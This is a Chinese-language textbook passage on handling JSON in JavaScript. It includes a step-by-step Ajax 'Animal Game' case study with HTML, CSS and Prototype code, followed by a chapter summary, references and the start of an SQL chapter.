## 示例 12.35 使用 Ajax.Request 获取 JSON 数据

JSON 的关键区别在于获取数据后对数据的处理方式。如果是 XML，我们会使用 XML DOM 遍历标签层次结构，从 ajax.responseXML 解析数据片段，并调用 getElementsByTagName 或 getAttribute 等函数。在 JSON 中，数据存储在 ajax.responseText 中，我们可以直接调用名为 JSON.parse 的全局浏览器函数来完全解析数据，并将其作为 JavaScript 对象返回。（某些浏览器也会将 JSON 数据放在名为 ajax.responseJSON 的对象中，但对此的支持不稳定，因此我们将避免使用。）示例 12.36 演示了解析和使用 Ajax 请求返回的 JSON 数据。此处检查的数据假设为前面示例 12.34 中显示的聊天日志数据。如你所见，JSON 允许你像使用代码中声明的对象一样使用数据。JSON.parse 返回的整体对象只有一个名为 messages 的属性，它是一个存储三个元素的数组。这三个数组元素中的每一个都是嵌套对象，包含三个名为 time、sender 和 body 的属性，它们全都是字符串。你的代码可以访问这些属性来利用服务器发送回来的数据。

```
function ajaxSuccess(ajax) {
 var data = JSON.parse(ajax.responseText);
 alert(data.messages[0].time); // 1:57
 alert(data.messages[2].sender); // Jessica Miller
 alert(data.messages.length); // 3
 for (var i = 0; i < data.messages.length; i++) {
 alert("Message from " + data.messages[i].sender + " at "
 data.messages[i].time + ": " + data.messages[i].body);
 }
}
```

## 示例 12.36 解析和使用 JSON 数据

如果你想执行相反的转换，即将对象转换为可作为 JSON 数据发送的字符串，可以使用 JSON.stringify 函数。我们在示例中不会使用该函数，但如果你的页面想以 JSON 格式将数据发布回服务器，它会很有用。

表 12.7 总结了在 JavaScript 中与 JSON 数据交互的两个全局函数。

| 函数名 | 描述 |
| :--- | :--- |
| JSON.parse(text) | 将给定的 JSON 数据字符串转换为等效的 JavaScript 对象并返回该对象 |
| JSON.stringify(object) | 将 JavaScript 对象转换为 JSON 数据字符串；JSON.parse 的补充函数 |

## 表 12.7 全局 JSON 函数

在便捷的 JSON 函数出现之前，通常通过调用名为 eval 的全局 JavaScript 函数来解析 JSON 数据，该函数接受一个文本字符串作为参数，并将该字符串作为 JavaScript 代码执行。这本质上与 JSON.parse 做的事情相同，只不过 eval 的安全性较低。任何嵌入在字符串中的代码都会被 eval 执行，包括试图损坏网页或泄露敏感数据的恶意代码。相比之下，JSON.parse 会仔细检查传递给它的字符串，以确保其不包含任何恶意内容。强烈不建议使用 eval（无论是用于 JSON 还是其他用途）。我们不会展示 eval 的代码示例，因为我们不想鼓励其使用。一些较旧的浏览器不支持 JSON.parse，但所有相对现代的浏览器（包括 Internet Explorer 8.0 及以上版本）都支持它。对于旧版浏览器，有可用的库可以增强浏览器并向其添加这些函数。请参阅参考部分。

## 示例程序：图书

假设服务器上有一个名为 books_json.php 的 PHP Web 服务，它以 JSON 格式输出图书信息。该服务与 XML 部分讨论的 books.php 服务相同（阅读本节时，你可能希望回到该示例参考），区别在于其数据以 JSON 格式返回。例如，考虑以下请求：

http://webster.cs.washington.edu/books_json.php?category=cooking

前面的请求将返回示例 12.37 中显示的 JSON 数据。该数据表示一个带有名为 books 的单个属性的 JavaScript 对象，该属性是嵌套对象的数组。对于此特定查询（“烹饪”类别），books 数组包含三个元素。每个元素都是一个对象，包含名为 category、year、price、title 和 author 的属性。

```
{
    "books": [
        {"category": "cooking", "year": 2009, "price": 22.00,
        "title": "Breakfast for Dinner", "author": "Amanda Camp"},
        {"category": "cooking", "year": 2010, "price": 75.00,
        "title": "21 Burgers for the 21st Century", "author": "Stuart Reges"},
        {"category": "cooking", "year": 2005, "price": 30.00,
        "title": "The Four Food Groups of Chocolate", "author": "Victoria Kirst"}
    ]
}
```

## 示例 12.37 图书类别查询的 JSON 数据响应

处理此类从服务器返回的 JSON 数据的代码如示例 12.38 所示。我们可以直接访问数据结果对象中存储的 books 数组，遍历图书并将关于它们的各种信息注入到屏幕上的网页中。

```
function showBooks(ajax) {
    // add all books from the JSON data to the page's bulleted list
    var data = JSON.parse(ajax.responseText);
    for (var i = 0; i < data.books.length; i++) {
        var li = document.createElement("li");
        li.innerHTML = data.books[i].title + ", by " +
        data.books[i].author + " (" + data.books[i].year + ")";
        $("books").appendChild(li);
    }
}
```

在售图书：

- 晚餐吃早餐，由 Amanda Camp (2009)
- 21世纪的21个汉堡，由 Stuart Reges (2010)
- 巧克力的四大食物类别，由 Victoria Kirst (2005)

## 示例 12.38 处理 JSON 图书数据

将示例 12.38 的代码与示例 12.30 中等效的 XML 处理代码进行对比，差异十分显著。尽管这两段代码执行完全相同的功能，但新的 JSON 代码要短得多、简单得多。对于此类任务，JSON 在传输和处理服务器端数据方面要方便得多。




确实，在这些示例中，JSON 比 XML 简洁简单得多，以至于引发了这样一个问题：为什么还要使用 XML。需要牢记的一个因素是，目前有大量现有的 Web 服务已经以 XML 输出其数据，并且未来不太可能改变，因此了解如何处理 XML 以使用这些服务非常重要。此外，虽然 XML 是一种相当通用的数据格式，但 JSON 的格式有些以 JavaScript 为中心（尽管它可以被其他语言使用）。在 JavaScript 中使用 JSON 带来的便利，在使用其他语言环境的 JSON 时并不总是存在。JSON 还缺少 XML 中存在的一些更高级功能，例如使用架构和 DTD 轻松验证 XML 数据的能力。两种格式都有其用途，并且在当今的 Web 上被广泛使用。

## Self-Check

- 17. 什么是 JSON？JSON 和 XML 之间有哪些相似之处和不同之处？
- 18. JSON 以何种方式表示数据？为什么以这种方式表示？
- 19. 哪个 JavaScript 函数将 JSON 数据转换为等效的 JavaScript 对象？为什么这个函数比之前的 `eval` 函数更适合转换 JSON 数据？
- 20. 以下格式错误的 JSON 数据有什么问题？总共有 5 种错误。

```
messages: {
  {
    time = 1:57,
    sender = Jessica Miller,
    body = "So do we have a title for the book yet?",
  },
  {
    time = 1:58,
    sender = Marty Stepp,
    body = "I was hoping we'd use one that is a pun on my name?",
  },
}
```

对于接下来的两个问题，假设服务以以下格式返回 JSON 数据：

```
{
  "firstName": "Billy",
  "lastName": "Gates",
  "age" : 12,
  "address" : "1234 5th Street",
  "phoneNumbers": [ "888-555-1234", "888-555-5678" ]
}
```

- 21. 如果上述 JSON 数据存储在变量 `ajax.responseText` 中，请编写一行或多行 JavaScript 代码，在警告框中弹出该人的全名 Billy Gates。
- 22. 如果上述 JSON 数据存储在变量 `ajax.responseText` 中，请编写一行或多行 JavaScript 代码，在警告框中弹出该人两个电话号码的信息。

## 12.5 案例研究：动物游戏

“20 个问题”游戏是计算机科学中的一个经典问题。在这个游戏中，用户想一个物体，程序向用户提出一系列是/否问题，试图弄清楚这个物体是什么。最终计算机做出一个猜测（“你的物体是螺丝刀吗？”），用户输入猜测是否正确。在一些版本的游戏中，如果猜测错误，用户会向程序输入一个新的问题/答案对，使其在下一局游戏中更聪明。

本案例研究实现了这个游戏的一个版本，其中所有对象都是动物。用户想一种动物，计算机提出一系列是/否问题来尝试猜出该动物。你可以在 http://www.animalgame.com/ 上玩这个游戏的真实版本。（animalgame.com 的维护者 Guy Carpenter 友好地借给我们他的数据用于本项目。）图 12.7 显示了游戏的预期外观。

### 动物游戏

![](img/b9238616310716971170a44e5b96fc70_491_0.png)

图 12.7 动物游戏网页，预期外观

代表计算机要提出的问题和要做出的猜测的数据已经在我们的 Web 服务器上提供；我们只需逐个问题/猜测地获取它，并在用户玩游戏时将其显示在网页上。从概念上讲，你可以将问题和答案视为一棵树，如图 12.8 所示。

![](img/b9238616310716971170a44e5b96fc70_491_1.png)

图 12.8 动物游戏问题树

计算机要提出的每个问题都有一个 ID 号、一个问题文本字符串，以及对另外两个子节点 ID 号的引用。每个子节点分别表示如果用户说“是”和如果用户说“否”时要提出的下一个问题。最终你会到达树的底部，找到表示答案猜测的节点，例如“它是马吗？”。问题树中的这些节点没有任何子节点。

动物游戏数据可通过名为 animalgame.php 的 Web 服务访问，可用以下 URL。

```
http://webster.cs.washington.edu/animalgame.php
```

要从此服务获取数据，必须提供一个名为 nodeid 的查询参数，存储你想从数据集中检索的问题/答案的整数。树的根问题“它能飞吗？”具有特殊 ID 1。要检索此问题，你将获取以下 URL：

```
http://webster.cs.washington.edu/animalgame.php?nodeid=1
```

该服务以 XML 形式发回其数据，格式如示例 12.39 所示。整个文档具有 node 标记，在此标记内有三个相关元素：一个 question 元素，其内部文本内容是要提出的问题；一个 yes 元素，其 nodeid 属性是如果用户对当前问题回答“是”时要获取的下一个问题的 ID；以及一个 no 元素，其 nodeid 属性是如果用户对当前问题回答“否”时要获取的下一个问题的 ID。

```
<node id="1">
<question>Can it fly?</question>
<yes nodeid="13" />
<no nodeid="5" />
</node>
```

### 示例 12.39 动物游戏问题 XML

一旦用户到达树底部的最终终端节点，XML 将具有略有不同的格式，如示例 12.40 所示。整个 node 元素将仅包含一个 answer 元素，其内部文本内容是要猜测的项目。

```
<node id="23428">
<answer>God</answer>
</node>
```

### 示例 12.40 动物游戏答案 XML

以下任务集将帮助我们逐步解决这个问题：

- 1. 为页面创建初始 HTML/CSS。
- 2. 编写 JavaScript 代码以显示游戏的初始是/否问题。
- 3. 编写使用 Ajax 获取更多问题和答案的代码。
- 4. 添加润色并完成整体游戏流程。

### 12.5.1 初始 HTML/CSS 内容

重新审视图 12.7 中的预期外观截图，我们可以看到页面的主要元素包括一个显示问题的 fieldset，以及另一个带有两个“是”和“否”按钮的 fieldset，供用户对该问题作出响应。我们可以用带有标题边框 legend 的 fieldset 元素来表示每个区域。

由于我们将把各种问题的文本插入页面，我们在问题区域内创建了一个 id 为 question 的最初为空的段落。我们还分别给是/否按钮赋予了 id 值 yes 和 no，因为我们最终需要处理对这些按钮的点击。示例 12.41 显示了完整的代码及其在浏览器中的初始外观。

```
<!DOCTYPE html>
<html>
<head>
<title>The Animal Game</title>
<link href="animalgame.css" type="text/css" rel="stylesheet" />
<script src="prototype.js" type="text/javascript"></script>
<script src="animalgame.js" type="text/javascript"></script>
</head>
<body>
<h1>The Animal Game</h1>
<p>Think of an animal, then let me guess it!</p>
<div id="container">
<fieldset>
<legend>Question</legend>
<p id="question"></p>
</fieldset>
<fieldset id="answer">
<legend>Answer</legend>
<button id="yes">Yes</button>
<button id="no">No</button>
</fieldset>
</div>
</body>
</html>
```

![](img/b9238616310716971170a44e5b96fc70_493_0.png)

### 示例 12.41 动物游戏 HTML 代码

一点 CSS 将使页面外观更加悦目。我们将创建一个样式表文件 animalgame.css，将两个 fieldset 浮动为两列布局，设置一些字体和各种文本的对齐方式，等等。由于 CSS 不是本章的重点，并且这里的 CSS 内容没有我们以前没见过的东西，我们将只显示样式表代码并继续。示例 12.42 显示了 CSS 内容以及将此样式表链接到页面后页面的改进外观。

```
#answerarea {
    width: 100px;
}
body {
    font: 12pt "Century Gothic", "Helvetica", "Arial", sans-serif;
}
button {
    font-size: 20pt;
    font-weight: bold;
    margin: 15px auto;
}
#container {
    margin: auto;
    width: 520px;
}
fieldset {
    background-color: #F0F0F0;
    float: left;
    height: 150px;
    margin-right: 15px;
    text-align: center;
}
h1, p {
    text-align: center;
}
#question {
    font-size: 16pt;
    text-align: center;
    width: 300px;
}
```

### 动物游戏

想一种动物，然后让我来猜猜！

![](img/b9238616310716971170a44e5b96fc70_494_0.png)

### 示例 12.42 动物游戏 CSS 样式表

### 12.5.2 使用 Ajax 获取问题数据

到目前为止，我们的游戏实际上并没有从 XML 数据中显示任何是/否问题或答案。要做到这一点，我们需要开始处理 animalgame.js，即附加到页面的 JavaScript 代码。首先，让我们让游戏获取并显示游戏的初始问题“它能飞吗？”。





页面加载时，我们必须使用 Ajax 获取初始问题 XML。在 window.onload 处理程序中，我们将创建一个 Prototype Ajax.Request 来获取 animalgame.php，并传递值为 1 的 nodeid 参数，因为 ID #1 表示问题树的根节点。我们将遵循常用的 Ajax 模板，指定请求的 onSuccess、onFailure 和 onException 属性。我们将指定一个名为 displayQuestion（尚未编写）的函数，在 Ajax 数据成功返回时运行。如果出现问题，它将运行本章前面介绍的标准 ajaxFailed 函数。（此处未重复。）示例 12.43 显示了代码。

```
window.onload = function() {
  // initialize the game at the first node of data
  new Ajax.Request("/animalgame.php",
  {
    method: "get",
    parameters: { nodeid: 1 },
    onSuccess: displayQuestion,
    onFailure: ajaxFailed,
    onException: ajaxFailed
  });
};
```

## 示例 12.43 获取根问题 XML 的页面加载代码

现在让我们编写 displayQuestion 函数。回顾一下，animalgame.php 返回的数据格式如下，如示例 12.39 所示：

```
<node id="1">
<question>Can it fly?</question>
<yes nodeid="13" />
<no nodeid="5" />
</node>
```

目前，我们只关心 XML question 元素的内容。因此，在我们的 displayQuestion 函数中，我们将请求 Ajax 对象的 responseXML 属性，以获取第一个标记为 question 的元素。我们通过调用 getElementsByTagName 并传入参数 "question" 来实现这一点，这将返回一组匹配元素的数组，然后访问该数组的元素 [0]。我们想要该 question 元素内部的文本，因此请求其 .firstChild.nodeValue。我们将此节点值作为 id 为 question 的段落的 innerHTML 放入页面中。示例 12.44 显示了完整代码。

```
// Parses the XML for the question and yes/no answers.
function displayQuestion(ajax) {
  var question = ajax.responseXML.getElementsByTagName("question")[0];
  var questionText = question.firstChild.nodeValue;
  $("question").innerHTML = questionText;
}
```

## 示例 12.44 显示问题 XML 的代码

图 12.9 显示了页面的全新初始外观，现在显示了初始问题。

## 动物猜谜游戏

想一个动物，然后让我来猜猜看！

![](img/b9238616310716971170a44e5b96fc70_496_0.png)

## 图 12.9 动物猜谜游戏修订后的初始外观

既然页面现在显示初始问题，我们还希望当用户单击“是”或“否”时，页面能进入后续问题。我们将在页面加载时为每个按钮附加 onclick 处理程序。当用户单击其中一个按钮时，我们需要从服务器获取另一个问题并显示其信息。这意味着我们将执行更多与已编写的请求类似的 Ajax 请求，但每个请求都将具有不同的 nodeid 查询参数值。一种避免冗余的好方法是将我们的 Ajax 请求代码转换为一个接受节点 ID 作为参数的辅助函数，如示例 12.45 所示。

```
window.onload = function() {
$("yes").onclick = yesClick; // not written yet
$("no").onclick = noClick; // not written yet
getNode(1); // initialize at the first node of data
};

// Fetches the next node of the game using Ajax.
function getNode(id) {
new Ajax.Request(
"/animalgame.php",
{
method: "get",
parameters: { nodeid: id },
onSuccess: displayQuestion,
onFailure: ajaxFailed,
onException: ajaxFailed
});
...
}
```

## 示例 12.45 从 XML 获取任意节点的代码

我们可以通过将 window.onload 中的数字 1 改为其他 ID（例如 13）来测试代码，并注意到页面现在会加载一个新的初始问题。

现在让我们编写单击“是”和“否”按钮的事件处理程序。单击其中一个按钮时，我们必须从 XML 数据中获取一个新问题。但是哪个问题呢？当我们获取游戏的初始问题“Can it fly?”时，该 XML 还包含有关如果用户回答是或否时应询问的下一个问题的 ID 信息。我们当前的代码忽略了该信息，因此不知道下一个问题应该问什么。要修复此问题，我们必须在 displayQuestion 方法中添加一些新代码，以从 XML 中提取是/否 ID。

回顾一下，是/否 ID 存储在 XML 中，作为带有 nodeid 属性的 yes/no 元素：

```
<node id="1">
<question>Can it fly?</question>
<yes nodeid="13" />
<no nodeid="5" />
</node>
```

要检索是/否 ID 值，我们将从 responseXML 中获取第一个带有 yes 标记的元素节点和第一个带有 no 标记的元素节点。然后，我们将通过在每个节点上调用 getAttribute 来请求其 nodeid 属性。为了在用户单击“是”或“否”按钮时稍后保留这些 ID，我们将分别将是/否 ID 放入名为 yesID 和 noID 的全局变量中。示例 12.46 显示了代码。

```
var yesID; // globals to remember next ID to fetch on Yes/No clicks
var noID;

// Parses the XML for the question and yes/no answers.
function displayQuestion(ajax) {
 var question = ajax.responseXML.getElementsByTagName("question")[0];
 var yesNode = ajax.responseXML.getElementsByTagName("yes")[0];
 var noNode = ajax.responseXML.getElementsByTagName("no")[0];

 var questionText = question.firstChild.nodeValue;
 $("question").innerHTML = questionText;

 yesID = yesNode.getAttribute("nodeid");
 noID = noNode.getAttribute("nodeid");
}
```

## 示例 12.46 从 XML 显示问题并记住是/否 ID 的代码

最后，当用户单击“是”或“否”时，我们希望在页面上显示下一个问题。我们可以在事件处理程序函数 yesClick 和 noClick 中通过调用我们编写的新 getNode 辅助函数，并将其参数设置为全局变量 yesID 或 noID 之一来实现这一点。这将从服务器获取相应节点的 XML 并在页面上显示问题。

```
// Called when 'Yes' is clicked; requests next node and updates page.
function yesClick() {
 getNode(yesID);
}

// Called when 'No' is clicked; requests next node and updates page.
function noClick() {
 getNode(noID);
}
```

图 12.10 显示了用户回答几个问题后页面的全新外观。我们现在已完成动物猜谜游戏的主流程，页面大部分可玩。

## 动物猜谜游戏

想一个动物，然后让我来猜猜看！

![](img/b9238616310716971170a44e5b96fc70_498_0.png)

## 图 12.10 具有回答问题功能的页面外观

## 12.5.3 游戏结束与润色

目前为止编写的游戏大部分可以正常工作，但当我们到达数据树底部时，它就会崩溃。在提出几个问题并多次单击“是”或“否”后，页面最终会显示如图 12.11 所示的错误。

![](img/b9238616310716971170a44e5b96fc70_498_1.png)

## 图 12.11 动物猜谜游戏页面上的 Ajax 错误

问题在于，服务器最终已经提出了足够多的是/否问题，准备猜测用户想的是什么动物，此时服务器返回的格式与之前不同：它包含一个 answer 元素，而不是 question、yes 和 no 元素。格式如下，首次出现在示例 12.40 中：

```
<node id="23428">
    <answer>God</answer>
</node>
```

当像这样带有“answer”XML 响应的数据发送回浏览器时，我们的 JavaScript 代码正在尝试访问标记名为 question 的元素，但不存在这样的元素。我们的代码需要修改以处理这种游戏结束情况。当我们收到 answer XML 响应时，应该询问用户这个答案是否是他/她想的动物。根据用户的响应，我们应该显示计算机是赢了还是输了游戏。

我们需要修改 displayQuestion 函数，以不同方式处理 question XML 响应和 answer XML 响应。我们可以采用的简单方法是使用 XML DOM 检查响应是包含 question 元素还是 answer 元素。目前，我们的函数请求标记名为 "question" 的元素数组，并将该数组的元素 [0] 保存到名为 question 的变量中。如果 XML 实际上是 answer，则不会有标记名为 "question" 的元素，因此变量 question 的值将是 undefined。我们可以通过在 if 语句中直接使用变量 question 本身作为测试条件来检查它是否已定义。回顾一下，如果 question 是 a



"truthy" 值（实际定义的对象），if 测试将通过。但如果 question 未定义，测试将失败，代码将执行其 else 分支。示例 12.47 显示部分代码。

```
// Parses the XML for the question and yes/no answers.
function displayQuestion(ajax) {
    var question = ajax.responseXML.getElementsByTagName("question")[0];
    if (question) {
        // this XML represents a question and its yes/no response.
        var yesNode = ajax.responseXML.getElementsByTagName("yes")[0];
        var noNode = ajax.responseXML.getElementsByTagName("no")[0];
        var questionText = question.firstChild.nodeValue;
        $("question").innerHTML = questionText;

        yesID = yesNode.getAttribute("nodeid");
        noID = noNode.getAttribute("nodeid");
    } else {
        // this XML represents an answer to guess
    }
}
```

## 示例 12.47 显示来自 XML 的问题或答案的代码

现在让我们考虑在 else 分支中应运行什么代码来处理答案 XML 响应。我们不应获取标签名为 question 的第一个元素，而应获取标签名为 answer 的第一个元素。此节点内的文本应显示在页面上，但不应像问题那样单独显示。由于文本将是像 "horse" 或 "elephant" 这样的动物名称，我们应用几个词将其包围，以便页面询问用户这是否是正确的动物，例如，"Is your animal horse?" 示例 12.48 显示了应放在 else 分支中以替换上述 ... 的代码。

```
} else {
    // this XML represents an answer to guess
    var answerNode = ajax.responseXML.getElementsByTagName("answer")[0];
    var answerText = answerNode.firstChild.nodeValue;
    $("question").innerHTML = "Is your animal: " + answerText + "?";
}
```

## 动物猜谜游戏

想一个动物，然后让我来猜！

![](img/b9238616310716971170a44e5b96fc70_499_0.png)

## 示例 12.48 显示来自 XML 的答案的代码

现在游戏正确地显示答案猜测。但从那之后，它的表现并不完全正确。此时，游戏中计算机正在对物品是什么进行最终猜测。如果用户说 Yes，计算机应显示诸如 "I won!" 之类的消息；如果用户单击 no，则显示 "I lost." 目前它不这样做；相反，它会联系服务器并请求另一组 XML 数据。

为了让我们的页面处理游戏结束，我们需要修改 Yes 和 No 按钮上的事件处理程序。如果游戏正在猜测答案，单击 Yes/No 应该显示胜负消息。目前，我们的游戏不记得它显示的是问题还是答案。我们可以尝试通过在页面上的问题段落中查找文本 "Is your animal:" 来推断这一点，但这是一种权宜之计；问题可能包含该文本。更好的方法是保留一个全局布尔值来表示是否已给出答案。如果没有（最初），布尔值为 false。但一旦我们在 displayQuestion 函数中显示答案节点，布尔值就会切换为 true。示例 12.49 显示了代码。

```
var answerGiven = false; // true if the game has guessed an answer yet

// Parses the XML for the question and yes/no answers.
function displayQuestion(ajax) {
    var question = ajax.responseXML.getElementsByTagName("question")[0];
    if (question) {
        ...
    } else {
        // this XML represents an answer to guess
        var answerNode = ajax.responseXML.getElementsByTagName("answer")[0];
        var answerText = answerNode.firstChild.nodeValue;
        $("question").innerHTML = "Is your animal: " + answerText + "?";
        answerGiven = true;
    }
}
```

## 示例 12.49 用于记住问题/答案状态的全局布尔变量

新增全局布尔值的目的是为了以后，当用户单击 Yes 或 No 时，我们可以在页面上显示适当的胜负消息。我们需要修改 yesClick 和 noClick 事件处理程序以适应这种情况，如示例 12.50 所示。

```
// Called when 'Yes' is clicked; requests next node and updates page.
function yesClick() {
    if (answerGiven) { // computer guessed an answer; it was correct
        $("question").innerHTML = "Yay, I won!";
    } else {
        getNode(yesID);
    }
}

// Called when 'No' is clicked; requests next node and updates page.
function noClick() {
    if (answerGiven) { // computer guessed an answer; it was incorrect
        $("question").innerHTML = "Aw, I lost. :-(";
    } else {
        getNode(noID);
    }
}
```

## 示例 12.50 改进的 Yes/No 按钮事件处理程序代码

## 动物猜谜游戏

想一个动物，然后让我来猜！！

![](img/b9238616310716971170a44e5b96fc70_501_0.png)

图 12.12 显示答案并单击 Yes 后的动物游戏外观

图 12.12 显示了在显示答案且用户单击 Yes 后的外观。此时游戏基本结束，只需稍作润色。目前，当游戏结束时，用户可以再次单击 Yes/No。这是不希望的，因为如果游戏说 "Yay, I won!" 而用户单击 No，它会变为 "Aww, I lost." 解决方法是在显示 "Yay" 或 "Aww" 消息时插入以下行，以禁止用户在游戏结束后单击 Yes/No：

```
$("yes").disabled = true;
$("no").disabled = true;
```

如果我们希望页面允许进行多轮游戏，可以在 HTML 中添加一个“重新开始”按钮。示例 12.51 显示了所需的额外 HTML 和 CSS 代码及其外观。

```
<div id="startoverarea">
<button id="startover">Start Over</button></div>
```

```
#startoverarea {
 clear: both;
 text-align: center;
}
```

## 动物猜谜游戏

想一个动物，然后让我来猜！！

![](img/b9238616310716971170a44e5b96fc70_501_1.png)

## 示例 12.51 添加“重新开始”按钮的 HTML/CSS 代码

为了使“重新开始”按钮可用，我们将之前用于启动游戏的 window.onload 代码的一部分提取出来，放入一个名为 startGame 的函数中，该函数可以在窗口加载时和单击“重新开始”按钮时调用。startGame 函数可以启用 Yes/No 按钮（以防它们之前因游戏结束而被禁用），并获取 ID 为 #1 的 XML 节点以启动游戏。示例 12.52 显示了代码。

```
window.onload = function() {
    $("yes").onclick = yesClick;
    $("no").onclick = noClick;
    $("startover").onclick = startGame;
    startGame();
};
```

```
// Called when a new game begins
function startGame() {
    $("yes").disabled = false;
    $("no").disabled = false;
    getNode(1); // initialize the game at the first node of data
}
```

## 示例 12.52 启用多轮猜谜游戏的代码

## 12.5.4 最终文件内容

在前面各部分的所有更改之后，animalgame.js 的完整代码如示例 12.53 所示。

```
// globals
var yesID;
var noID; // ID of next 'yes' answer on server
var answerGiven = false; // true if the game has guessed an answer yet

window.onload = function() {
    $("yes").onclick = yesClick;
    $("no").onclick = noClick;
    $("startover").onclick = startGame;
    startGame();
};

// Called when a new game begins.
function startGame() {
    $("yes").disabled = false;
    $("no").disabled = false;
    getNode(1); // initialize the game at the first node of data
}

// Called when game is over to disable buttons from further clicking.
function endGame() {
    $("yes").disabled = true;
    $("no").disabled = true;
}
```

## 示例 12.53 animalgame.js 的最终内容

```
// Fetches the next node of the game using Ajax.
function getNode(id) {
    new Ajax.Request("/animalgame.php",
    {
        method: "get",
        parameters: { nodeid: id },
        onSuccess: displayQuestion,
        onFailure: ajaxFailed,
        onException: ajaxFailed
    });
}
```

```
// Called when 'Yes' is clicked; requests next node and updates page.
function yesClick() {
    if (answerGiven) {
        $("question").innerHTML = "Yay, I won!";
        endGame(); // computer guessed an answer, and "Yes" it was correct
    } else {
        getNode(yesID);
    }
}
```

```
// Called when 'No' is clicked; requests next node and updates page.
function noClick() {
    if (answerGiven) {
        $("question").innerHTML = "Aww, I lost. :-(";
        endGame(); // computer guessed an answer, and "No" it was not correct
    } else {
        getNode(noID);
    }
}
```

```
// Parses the XML for the question and yes/no answers.
function displayQuestion(ajax) {
    var question = ajax.responseXML.getElementsByTagName("question")[0];
    if (question) { // XML represents a question and its yes/no response
        var yesNode = ajax.responseXML.getElementsByTagName("yes")[0];
        var noNode = ajax.responseXML.getElementsByTagName("no")[0];
        var questionText = question.firstChild.nodeValue;
        $("question").innerHTML = questionText;
        yesID = yesNode.getAttribute("nodeid");
        noID = noNode.getAttribute("nodeid");
    } else { // XML represents an answer to guess
        var answerNode = ajax.responseXML.getElementsByTagName("answer")[0];
        var answerText = answerNode.firstChild.nodeValue;
        $("question").innerHTML = "Is your animal: " + answerText + "?";
        answerGiven = true;
    }
}
```



## Chapter Summary

- Ajax（异步 JavaScript 和 XML）是一组技术，允许网页在后台从 Web 服务器获取数据并动态显示在页面上。
- WebServer 中用于启用 Ajax 的关键设施是 XMLHttpRequest 对象，它允许你从服务器请求数据并在数据到达时收到通知。
- Ajax 请求可以同步发出（使用户等待直到请求完成），也可以异步发出（在后台进行，而不让用户等待）。异步请求提供更愉悦的用户体验，因此推荐使用。
- Ajax 代码受到各种安全限制。最显著的是，Ajax 请求只能从托管该网页的服务器获取数据。
- Prototype 提供了一个 Ajax.Request 对象，它以更易用的方式封装了 XMLHttpRequest 和 Ajax 的功能，并附带其他 Ajax 改进。
- XML 是一种用于存储层次结构数据及其相关信息的语言语法。XML 使用标签、元素和属性，类似于 HTML，但允许的标签集由你决定。
- JavaScript 可以使用其 XML 文档对象模型（DOM）来检查和处理 XML 数据，该模型将 XML 文档及其每个元素和属性表示为对象。可以使用 Ajax 从服务器获取 XML 数据，并使用 XML DOM 进行处理。
- JavaScript 对象表示法（JSON）是 XML 的替代数据格式，它使用基本上与在 JavaScript 中声明对象所用的语法相同的语法来表示数据。
- JavaScript 代码可以使用 JSON.parse 等函数轻松检查 JSON 数据。
- 一旦 JSON 数据从服务器返回并被解析，就可以像访问在 JavaScript 代码中声明的对象一样访问它。这使得解析和使用数据变得简单。

## References

- Ajax，一种 Web 应用的新方法，作者 Jesse James Garrett（创造了“Ajax”术语）：http://www.adaptivepath.com/ideas/essays/archives/000385.php
- W3Schools Ajax 教程：http://www.w3schools.com/Ajax/
- Tizag Ajax 教程：http://www.tizag.com/ajaxTutorial/
- Prototype 和 Ajax：http://www.prototypejs.org/learn/introduction-to-ajax
- 维基百科，XMLHttpRequest：http://en.wikipedia.org/wiki/XMLHttpRequest
- 维基百科，XML：http://en.wikipedia.org/wiki/XML
- W3Schools XML DOM 教程：http://www.w3schools.com/dom/default.asp
- Microsoft XML DOM 初学者指南：http://msdn.microsoft.com/en-us/library/aa468547.aspx
- DevGuru XML DOM 参考：http://www.devguru.com/Technologies/xmldom/QuickRef/xmldom_intro.html
- Mozilla 开发者中心，JavaScript 异常处理语句：https://developer.mozilla.org/en/Core_JavaScript_1.5_Guide/Exception_Handling_Statements
- JSON 官方主页：http://json.org/
- Mozilla 开发者中心，JSON：https://developer.mozilla.org/en/JSON
- 维基百科，JSON http://en.wikipedia.org/wiki/JSON
- 旧版浏览器的 JSON 库：https://github.com/douglascrockford/JSON-js
- PHP JSON 支持：http://www.php.net/JSON

# 第 13 章 关系数据库和 SQL

![](img/b9238616310716971170a44e5b96fc70_506_0.png)

> SELECT 4, 8 FROM A WHERE X=3;

## 简介

- 章节大纲
- 13.1 数据库基础
- 13.1.1 动机
- 13.1.2 示例数据库：imdb
- 13.2 SQL
- 13.2.1 连接到 MySQL
- 13.2.2 数据库/表信息
- 13.2.3 SELECT 语句
- 13.2.4 过滤结果：WHERE
- 13.2.5 排序：ORDER BY, LIMIT
- 13.2.6 聚合：GROUP BY, HAVING
- 13.2.7 修改：INSERT,UPDATE,DELETE
- 13.3 多表查询
- 13.3.1 笛卡尔积
- 13.3.2 连接
- 13.3.3 键
- 13.3.4 设计查询
- 13.4 在 PHP 中查询数据库
- 13.4.1 连接到数据库
- 13.4.2 执行查询
- 13.4.3 错误检查
- 13.5 案例研究：冒险推荐
- 13.5.1 索引页面
- 13.5.2 冒险推荐页面
- 13.5.3 最终文件内容

到目前为止，我们 Web 应用程序访问的数据都存储在服务器上的文本或 XML 文件等扁平文件中。将数据存储为扁平文件对于小型单用户 Web 应用程序来说没问题，但为了支持数百万用户访问海量数据的 Web 应用程序，需要一种更高级的数据存储系统。关系数据库应运而生。

数据库自 20 世纪 70 年代以来就已存在，是大多数 Web 应用程序的支柱。要正确设计、创建和维护一个繁忙的数据库需要多年的经验，通常由高薪的数据库管理员极客类型人员完成。在本章中，我们将把复杂的事情留给他们，专注于从 Web 应用程序访问数据库中数据的任务。

## 13.1 数据库基础

- 关系数据库
- 一组组织成表格的数据，行表示记录，列表示每条记录中的数据字段，关系连接各个表。
- 关系数据库管理系统（RDBMS）
- 用于管理数据库并允许你查询它们的软件包。

数据库是相关数据的结构化集合。最常见的类型是关系数据库，由 E. F. Codd 于 1970 年在 IBM 发明。数据存储在行和列的二维表中，关系是数据片段之间的连接。每一行（也称为元组或记录）是一个数据项或对象，每一列（或字段）是该对象的一个属性。表就像 C++ 或 Java 类，每一行是一个对象，列存储对象的字段。

